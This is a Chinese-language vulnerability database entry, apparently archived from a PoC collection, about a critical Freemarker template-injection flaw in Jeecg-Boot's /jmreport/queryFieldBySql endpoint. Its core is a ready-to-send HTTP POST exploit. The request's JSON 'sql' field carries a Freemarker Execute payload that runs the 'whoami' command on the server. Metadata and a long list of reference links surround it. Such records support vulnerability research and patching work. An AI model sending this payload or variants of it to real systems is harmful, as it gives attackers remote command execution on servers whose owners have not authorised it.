---
title: Jeecg-Boot Freemarker /jmreport/queryFieldBySql 模版注入漏洞
cve: ''
severity: 严重
type: SSTI
vendor: jeecg
product: Jeecg
published: '2023-08-13'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/303e5415-c11d-4a5d-8f81-b5279d264262
biupoc_url: https://poc.biu.life/ti/h5Gj2L6Ui60vgxf2eYONGeo6Y6CfBQJMY5_0cOf4zVcDhkdT_NNgptTd6LkrYKEOjtTh9McsvXEUDj06PWkzRj6fAVOCA3ORRfn0p30GMFOQMua4BEVTTuMROg
references:
- https://stack.chaitin.com/vuldb/detail/303e5415-c11d-4a5d-8f81-b5279d264262
- https://github.com/zan8in/pocwiki/blob/main/JeecgBoot%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17665454.html
- https://blog.csdn.net/xiayu729100940/article/details/136847745
- https://zhuanlan.zhihu.com/p/1888282077968958078
- https://whoopsunix.com/docs/java/named%20module/
- https://blog.certcube.com/jeecgboot-jimureport-ssti-rce-cve-2023-4450/
- https://zhi.oscs1024.com/4711.html
- https://comate.baidu.com/zh/page/ec8rk54s6yz
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/JeecgBoot-SSTI-CVE-2023-4450.md
- https://c0olw.github.io/2023/08/15/JeecgBoot-SSTI%E4%BB%A5%E5%8F%8AJDBC-RCE/
- https://nic.xaut.edu.cn/info/11846/332381.htm
- https://stack.chaitin.com/techblog/detail/208
- https://cn-sec.com/archives/1963515.html
- https://www.ddpoc.com/DVB-2023-5089.html
- https://cloud.tencent.com/developer/news/1159838
- https://zhuanlan.zhihu.com/p/650231254
- https://qkl.seebug.org/vuldb/ssvid-99746
- https://www.cnblogs.com/uein/p/17639379.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/jeecg-boot/jeecg-boot-queryFieldBySql-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2023/CVE-2023-4450.yaml
- https://github.com/vulhub/vulhub/blob/master/jimureport/CVE-2023-4450/README.md
---

# Jeecg-Boot Freemarker /jmreport/queryFieldBySql 模版注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/h5Gj2L6Ui60vgxf2eYONGeo6Y6CfBQJMY5_0cOf4zVcDhkdT_NNgptTd6LkrYKEOjtTh9McsvXEUDj06PWkzRj6fAVOCA3ORRfn0p30GMFOQMua4BEVTTuMROg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SSTI
- **影响产品**：Jeecg
- **收录日期**：2023-08-13
- **PoC 状态**：Public

## 描述

Jeecg-Boot Freemarker /queryFieldBySql 模版注入漏洞

## PoC

```http
POST /jeecg-boot/jmreport/queryFieldBySql HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 100
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/116.0

{"sql":"select '<#assign value=\"freemarker.template.utility.Execute\"?new()>${value(\"whoami\")}'"}
```

独立文件：[`pocs/2023/2023_jeecg-boot-freemarker-jmreport-queryfieldbysql-模版注入漏洞.http`](../../pocs/2023/2023_jeecg-boot-freemarker-jmreport-queryfieldbysql-模版注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/303e5415-c11d-4a5d-8f81-b5279d264262
- https://github.com/zan8in/pocwiki/blob/main/JeecgBoot%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17665454.html
- https://blog.csdn.net/xiayu729100940/article/details/136847745
- https://zhuanlan.zhihu.com/p/1888282077968958078
- https://whoopsunix.com/docs/java/named%20module/
- https://blog.certcube.com/jeecgboot-jimureport-ssti-rce-cve-2023-4450/
- https://zhi.oscs1024.com/4711.html
- https://comate.baidu.com/zh/page/ec8rk54s6yz
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/JeecgBoot-SSTI-CVE-2023-4450.md
- https://c0olw.github.io/2023/08/15/JeecgBoot-SSTI%E4%BB%A5%E5%8F%8AJDBC-RCE/
- https://nic.xaut.edu.cn/info/11846/332381.htm
- https://stack.chaitin.com/techblog/detail/208
- https://cn-sec.com/archives/1963515.html
- https://www.ddpoc.com/DVB-2023-5089.html
- https://cloud.tencent.com/developer/news/1159838
- https://zhuanlan.zhihu.com/p/650231254
- https://qkl.seebug.org/vuldb/ssvid-99746
- https://www.cnblogs.com/uein/p/17639379.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/jeecg-boot/jeecg-boot-queryFieldBySql-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2023/CVE-2023-4450.yaml
- https://github.com/vulhub/vulhub/blob/master/jimureport/CVE-2023-4450/README.md
